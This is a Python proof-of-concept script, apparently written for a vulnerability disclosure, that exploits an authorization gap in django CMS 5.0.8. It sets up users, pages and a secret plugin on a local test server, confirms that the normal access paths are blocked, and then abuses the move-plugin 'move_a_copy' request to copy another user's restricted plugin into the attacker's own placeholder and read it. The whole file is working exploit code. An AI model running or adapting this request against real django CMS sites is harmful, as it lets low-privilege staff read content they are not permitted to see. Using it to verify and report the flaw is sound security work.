#!/usr/bin/env python3
"""django CMS 5.0.8: move-plugin "paste" (move_a_copy) path skips source-side permission.
The GHSA-4xfr-4p46-gc6p fix added source checks to copy-to-clipboard only.
Usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, random, string, html, json
import urllib.request, urllib.parse, urllib.error, http.cookiejar
from html.parser import HTMLParser

B = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:8000'
PW = 'Local-test-only-0001!'
ADMIN = ('siteadmin', PW)
TAG = ''.join(random.choice(string.ascii_lowercase) for _ in range(8))
SECRET = 'TOPSECRET-' + TAG.upper()

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

class S:
    def __init__(s):
        s.cj = http.cookiejar.CookieJar()
        s.o = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(s.cj))
    def csrf(s):
        for c in s.cj:
            if c.name == 'csrftoken':
                return c.value
    def req(s, path, data=None):
        h = {'Referer': B + '/en/admin/'}
        if data is not None:
            h['X-CSRFToken'] = s.csrf() or ''
            if isinstance(data, dict):
                data = list(data.items())
            data = urllib.parse.urlencode([tuple(x) for x in data]).encode()
        r = urllib.request.Request(B + path, data=data, headers=h)
        try:
            resp = s.o.open(r, timeout=60)
            return resp.status, resp.read().decode('utf-8', 'replace'), resp.url
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace'), path
    def login(s, u, p=PW):
        s.req('/en/admin/login/')
        st, b, url = s.req('/en/admin/login/?next=/en/admin/',
                           {'username': u, 'password': p, 'csrfmiddlewaretoken': s.csrf(), 'next': '/en/admin/'})
        if not any(c.name == 'sessionid' for c in s.cj):
            fail('login failed for %s' % u)

class FormParser(HTMLParser):
    """Collects the default submission values of every field in the page."""
    def __init__(s):
        super().__init__(convert_charrefs=True)
        s.fields = []; s.sel = None; s.ta = None; s.opts = {}
    def handle_starttag(s, tag, a):
        a = dict(a)
        if tag == 'input' and a.get('name'):
            t = (a.get('type') or 'text').lower()
            if t in ('submit', 'button', 'image', 'file'):
                return
            if t in ('checkbox', 'radio') and 'checked' not in a:
                return
            s.fields.append([a['name'], a.get('value', 'on' if t == 'checkbox' else '')])
        elif tag == 'select' and a.get('name'):
            s.sel = a['name']; s.opts[s.sel] = []
        elif tag == 'option' and s.sel:
            s.opts[s.sel].append([a.get('value', ''), 'selected' in a, ''])
        elif tag == 'textarea' and a.get('name'):
            s.ta = [a['name'], '']
    def handle_data(s, d):
        if s.ta is not None:
            s.ta[1] += d
        elif s.sel and s.opts[s.sel]:
            s.opts[s.sel][-1][2] += d
    def handle_endtag(s, tag):
        if tag == 'select' and s.sel:
            for v, selected, _ in s.opts[s.sel]:
                if selected:
                    s.fields.append([s.sel, v])
            s.sel = None
        elif tag == 'textarea' and s.ta is not None:
            s.fields.append(s.ta); s.ta = None

def parse(body):
    p = FormParser(); p.feed(body); return p

def submit(sess, path, overrides, drop_prefix=None, keep=None):
    st, b, _ = sess.req(path)
    if st != 200:
        fail('GET %s -> %s' % (path, st))
    p = parse(b)
    fields = [f for f in p.fields if '__prefix__' not in f[0] and f[0] not in overrides]
    if keep:
        fields = [f for f in fields if keep(f[0])]
    data = fields + [[k, v] for k, vs in overrides.items() for v in (vs if isinstance(vs, list) else [vs])]
    data = [f for f in data if f[0] != 'csrfmiddlewaretoken'] + [['csrfmiddlewaretoken', sess.csrf()]]
    return sess.req(path, data), p

admin = S(); admin.login(*ADMIN)

# ---------- users ----------
WANT = ['Notes | note | Can add note', 'Notes | note | Can change note', 'Notes | note | Can delete note',
        'django CMS | page | Can add page', 'django CMS | page | Can change page',
        'django CMS | plugin | Can add plugin', 'django CMS | plugin | Can change plugin',
        'django CMS | plugin | Can delete plugin', 'django CMS | placeholder | Can use Structure mode']

def make_user(name):
    (st, b, url), _ = submit(admin, '/en/admin/auth/user/add/',
                             {'username': name, 'password1': PW, 'password2': PW, 'usable_password': 'true', '_save': 'Save'})
    m = re.search(r'/auth/user/(\d+)/change/', url) or re.search(r'/auth/user/(\d+)/change/', b)
    if not m:
        st, b, url = admin.req('/en/admin/auth/user/?q=' + name)
        m = re.search(r'/auth/user/(\d+)/change/', b)
    if not m:
        fail('cannot create user ' + name)
    uid = m.group(1)
    st, b, _ = admin.req('/en/admin/auth/user/%s/change/' % uid)
    opts = parse(b).opts.get('user_permissions', [])
    perm_ids = [v for v, _, label in opts if label.strip() in WANT]
    if len(perm_ids) < 6:
        fail('permission options not found')
    (st, b, url), _ = submit(admin, '/en/admin/auth/user/%s/change/' % uid,
                             {'is_staff': 'on', 'is_active': 'on', 'user_permissions': perm_ids, '_save': 'Save'})
    if st != 200 or '/change/' in url:
        fail('cannot set permissions on ' + name)
    return uid

attacker = 'att_' + TAG
owner = 'own_' + TAG
att_id = make_user(attacker)
own_id = make_user(owner)
print('created users', attacker, att_id, owner, own_id)

# ---------- pages ----------
def make_page(title, slug):
    (st, b, url), _ = submit(admin, '/en/admin/cms/pagecontent/add/?language=en',
                             {'title': title, 'slug': slug, '_save': 'Save'})
    st, b, _ = admin.req('/en/admin/cms/pagecontent/get-tree/?language=en')
    # locate this page's row in the tree by its title
    i = b.find(html.escape(title))
    if i < 0:
        fail('page not found in tree: ' + title)
    seg = b[max(0, i - 20000):i]
    pids = re.findall(r'/cms/page/(\d+)/advanced-settings/', seg)
    prev = re.findall(r'/placeholder/object/(\d+)/preview/(\d+)/', seg)
    pid = pids[-1] if pids else None
    ctid_pc = prev[-1] if prev else None
    if not pid or not ctid_pc:
        fail('cannot find ids for page ' + title)
    return pid, ctid_pc[0], ctid_pc[1]

pa = make_page('Att area ' + TAG, 'att-area-' + TAG)
pb = make_page('Owner secret ' + TAG, 'own-secret-' + TAG)
print('pages: attacker area page=%s content=%s, owner page=%s content=%s' % (pa[0], pa[2], pb[0], pb[2]))

def placeholder_of(sess, ct, pc):
    st, b, _ = sess.req('/en/admin/cms/placeholder/object/%s/edit/%s/' % (ct, pc))
    m = re.search(r'cms-placeholder-(\d+)', b)
    if st != 200 or not m:
        fail('no placeholder for content %s (%s)' % (pc, st))
    return m.group(1)

ph_a = placeholder_of(admin, pa[1], pa[2])
ph_b = placeholder_of(admin, pb[1], pb[2])

def add_note(sess, ph, body):
    path = '/en/admin/cms/placeholder/add-plugin/?' + urllib.parse.urlencode(
        {'placeholder_id': ph, 'plugin_type': 'NotePlugin', 'plugin_language': 'en', 'plugin_position': 1})
    (st, b, _), _ = submit(sess, path, {'body': body, '_save': 'Save'})
    if st != 200:
        fail('add plugin failed %s' % st)

add_note(admin, ph_a, 'attacker note ' + TAG)
add_note(admin, ph_b, SECRET)
st, b, _ = admin.req('/en/admin/cms/placeholder/object/%s/structure/%s/' % (pb[1], pb[2]))
m = re.search(r'cms-plugin-(\d+)', b)
if SECRET not in b or not m:
    fail('secret plugin not set up')
secret_plugin = m.group(1)

# ---------- page permissions ----------
def grant(page_id, uid, view_only):
    path = '/en/admin/cms/page/%s/advanced-settings/' % page_id
    st, b, _ = admin.req(path)
    if view_only:
        pre = 'pagepermission_set'
        ov = {pre + '-TOTAL_FORMS': '1', pre + '-INITIAL_FORMS': '0',
              pre + '-0-page': page_id, pre + '-0-user': uid, pre + '-0-grant_on': '5', pre + '-0-can_view': 'True'}
    else:
        pre = 'pagepermission_set-2'
        ov = {pre + '-TOTAL_FORMS': '1', pre + '-INITIAL_FORMS': '0',
              pre + '-0-page': page_id, pre + '-0-user': uid, pre + '-0-grant_on': '5',
              pre + '-0-can_add': 'on', pre + '-0-can_change': 'on', pre + '-0-can_delete': 'on'}
    (st, b, url), _ = submit(admin, path, ov)
    if st != 200 or 'errorlist' in b:
        errs = re.findall(r'errorlist[^>]*>(.*?)</ul>', b, re.S)
        fail('grant failed on page %s: %s %s' % (page_id, st, errs[:3]))

grant(pa[0], att_id, view_only=False)       # attacker may edit "Att area"
grant(pb[0], own_id, view_only=True)        # owner-only view: page B is view-restricted
grant(pb[0], own_id, view_only=False)       # owner may edit page B; attacker has nothing on B

# ---------- attacker ----------
att = S(); att.login(attacker)
st, b, _ = att.req('/en/admin/cms/placeholder/object/%s/edit/%s/' % (pa[1], pa[2]))
m = re.search(r'"clipboard":\s*\{\s*"id":\s*"?(\d+)', b)
if st != 200 or not m:
    fail('attacker cannot open own page edit view (%s) - setup problem' % st)
clipboard = m.group(1)
print('attacker can edit own page; clipboard placeholder', clipboard)

# controls: the permission rules hold on the normal and on the fixed paths
ok = True
st, b, _ = att.req('/en/admin/cms/placeholder/object/%s/structure/%s/' % (pb[1], pb[2]))
print('control 1: attacker structure view of owner page ->', st, 'secret visible' if SECRET in b else 'secret hidden')
ok &= SECRET not in b
st, b, _ = att.req('/en-us/' if False else '/en/own-secret-%s/' % TAG)
print('control 2: attacker frontend view of owner page ->', st, 'secret visible' if SECRET in b else 'secret hidden')
ok &= SECRET not in b
st, b, _ = att.req('/en/admin/cms/placeholder/copy-plugins/',
                   {'source_language': 'en', 'source_placeholder_id': ph_b, 'source_plugin_id': secret_plugin,
                    'target_language': 'en', 'target_placeholder_id': clipboard})
print('control 3: copy secret plugin to clipboard (GHSA-4xfr fix) ->', st)
ok &= st == 403 and SECRET not in b
st, b, _ = att.req('/en/admin/cms/placeholder/edit-plugin/%s/' % secret_plugin)
print('control 4: open secret plugin edit form ->', st, 'secret visible' if SECRET in b else 'secret hidden')
ok &= SECRET not in b
if not ok:
    fail('controls did not hold; cannot demonstrate a gap')

# the gap: paste (move_a_copy) the foreign plugin into a placeholder the attacker can edit
st, b, _ = att.req('/en/admin/cms/placeholder/move-plugin/',
                   {'plugin_id': secret_plugin, 'placeholder_id': ph_a, 'move_a_copy': '1',
                    'target_language': 'en', 'target_position': '1'})
print('gap: move-plugin move_a_copy=1 of secret plugin into own placeholder ->', st,
      'secret in response' if SECRET in b else '')
st2, b2, _ = att.req('/en/admin/cms/placeholder/object/%s/structure/%s/' % (pa[1], pa[2]))
print('attacker structure view of own page ->', st2, 'secret visible' if SECRET in b2 else 'secret hidden')
if st == 200 and SECRET in b2:
    print('leaked:', re.findall(re.escape(SECRET), b2)[0])
    print('PROOF: OK'); sys.exit(0)
fail('gap not shown')
